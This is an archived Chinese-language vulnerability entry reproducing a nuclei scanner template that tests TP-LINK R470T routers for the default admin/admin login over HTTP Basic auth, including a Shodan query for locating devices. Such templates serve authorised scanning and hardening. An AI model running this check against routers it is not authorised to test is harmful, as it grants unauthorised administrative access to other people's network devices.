---
title: 'tplink-r470t-default-login: TP-LINK Router R470T - Default-Login'
cve: ''
severity: 高危
type: ''
vendor: tp-link
product: TPLINK Router R470T
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/tplink/tplink-r470t-default-login.yaml
biupoc_url: https://poc.biu.life/ti/2LL643pDieW2P6ZTqqydykDCLADK4RUAxupTsmeyHWHxSZlUEV6GPxhOFUdjjqA84J4teVIN-Ra0WxMc4c-ZBe1qKECnESCSvIIQh7mT2SU
references:
- https://www.tp-link.com/us/support/faq/87/
- https://emulator.tp-link.com/TL-R470T+_UN_6.0-Emulator-180929/login.html
- https://modemly.com/TP-Link-TL-R470T-Plus-router-setup
- https://www.routerdefaults.org/tp-link/tl-r470t-plus
- https://static.tp-link.com/resources/document/TL-R470T_v2_User_Guide.pdf
- https://www.cleancss.com/router-default/TP-Link/TL-R470T_Plus
- https://www.hardreset.info/devices/tp-link/tp-link-tl-r470t-plus/faq/default-password/default-password-tplink/
- https://portforward.com/tp-link/passwords/
- https://www.192-168-1-1-ip.co/router/tp-link/tl-r470t/8158/
- https://community.tp-link.com/en/business/forum/topic/263804
- https://www.tp-link.com/sg/support/faq/87/
- https://static.tp-link.com/resources/document/TL-R470T_V2_QIG_7106503826.pdf
---

# tplink-r470t-default-login: TP-LINK Router R470T - Default-Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2LL643pDieW2P6ZTqqydykDCLADK4RUAxupTsmeyHWHxSZlUEV6GPxhOFUdjjqA84J4teVIN-Ra0WxMc4c-ZBe1qKECnESCSvIIQh7mT2SU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：TPLINK Router R470T
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: tplink-r470t-default-login

info:
  name: TP-LINK Router R470T - Default-Login
  author: ritikchaddha
  severity: high
  reference:
    - http://cdn.cnetcontent.com/73/f6/73f6abc0-ef95-48d8-a55f-5ea3f5816332.pdf
  metadata:
    verified: true
    max-request: 1
    shodan-query: "r470t"
  tags: tp-link,r470t,default-login,misconfig,vuln

variables:
  username: "admin"
  password: "admin"

http:
  - raw:
      - |
        @timeout: 20s
        GET /userRpm/MenuRpm.htm HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    host-redirects: true
    max-redirects: 2
    matchers-condition: and
    matchers:
      - type: word
        part: response
        words:
          - "SystemStatisticRpm"
          - "DiagnosticRpm"
          - "R470T"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a004630440220296fa83beb9568920adfa03885276e52a8eab6b47eb988844b4edef6b64fa59102205a455c1d864ce149982eb970391bf07a6aab4308bd842978255dc74efbe4d97c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tplink-r470t-default-login-tp-link-router-r470t-default-login.yaml`](../../pocs/2025/2025_tplink-r470t-default-login-tp-link-router-r470t-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/tplink/tplink-r470t-default-login.yaml
- https://www.tp-link.com/us/support/faq/87/
- https://emulator.tp-link.com/TL-R470T+_UN_6.0-Emulator-180929/login.html
- https://modemly.com/TP-Link-TL-R470T-Plus-router-setup
- https://www.routerdefaults.org/tp-link/tl-r470t-plus
- https://static.tp-link.com/resources/document/TL-R470T_v2_User_Guide.pdf
- https://www.cleancss.com/router-default/TP-Link/TL-R470T_Plus
- https://www.hardreset.info/devices/tp-link/tp-link-tl-r470t-plus/faq/default-password/default-password-tplink/
- https://portforward.com/tp-link/passwords/
- https://www.192-168-1-1-ip.co/router/tp-link/tl-r470t/8158/
- https://community.tp-link.com/en/business/forum/topic/263804
- https://www.tp-link.com/sg/support/faq/87/
- https://static.tp-link.com/resources/document/TL-R470T_V2_QIG_7106503826.pdf
